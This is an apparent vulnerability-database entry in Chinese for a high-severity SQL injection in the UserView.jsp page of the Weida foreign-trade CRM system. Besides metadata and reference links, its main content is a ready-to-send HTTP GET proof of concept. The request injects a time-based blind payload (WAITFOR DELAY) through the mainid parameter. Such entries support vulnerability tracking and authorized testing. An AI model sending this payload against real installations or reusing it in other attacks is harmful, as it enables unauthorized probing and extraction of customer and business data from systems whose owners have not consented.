---
title: 维达外贸客户关系管理系统 UserView.jsp SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 维达外贸客户关系管理系统
published: '2025-11-11'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1988069370873647104
biupoc_url: https://poc.biu.life/ti/Q9EEz0RpbgY20Y2TH2MU6sju9gHDKJOF5_5mX9XyLVfd1TB9Ris0KfrdLTiOy01PWe8yDyVON4JSoqBonPMWsuOOYxfN-VBcizDsCKiZOYZ1YhjV_ZZS2Fj1nGM
references:
- https://cn-sec.com/archives/4777371.html
- https://www.gm7.org/archives/16880
- https://cn-sec.com/archives/4685891.html
- https://www.wlaqsys.com/archives/12637
- https://cn-sec.com/archives/tag/userview-jsp
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://www.wlaqsys.com/archives/12605
- https://www.gm7.org/archives/32778
---

# 维达外贸客户关系管理系统 UserView.jsp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Q9EEz0RpbgY20Y2TH2MU6sju9gHDKJOF5_5mX9XyLVfd1TB9Ris0KfrdLTiOy01PWe8yDyVON4JSoqBonPMWsuOOYxfN-VBcizDsCKiZOYZ1YhjV_ZZS2Fj1nGM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：维达外贸客户关系管理系统
- **收录日期**：2025-11-11
- **PoC 状态**：Public

## 描述

维达外贸客户关系管理系统 UserView.jsp SQL注入漏洞

## PoC

```http
GET /wap/common/admin/UserView.jsp?mainid=1%27%3BWAITFOR+DELAY+%270%3A0%3A8%27--%2Bq HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.198 Safari/537.36
```

独立文件：[`pocs/2025/2025_维达外贸客户关系管理系统-userview-jsp-sql注入漏洞.http`](../../pocs/2025/2025_维达外贸客户关系管理系统-userview-jsp-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1988069370873647104
- https://cn-sec.com/archives/4777371.html
- https://www.gm7.org/archives/16880
- https://cn-sec.com/archives/4685891.html
- https://www.wlaqsys.com/archives/12637
- https://cn-sec.com/archives/tag/userview-jsp
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://www.wlaqsys.com/archives/12605
- https://www.gm7.org/archives/32778
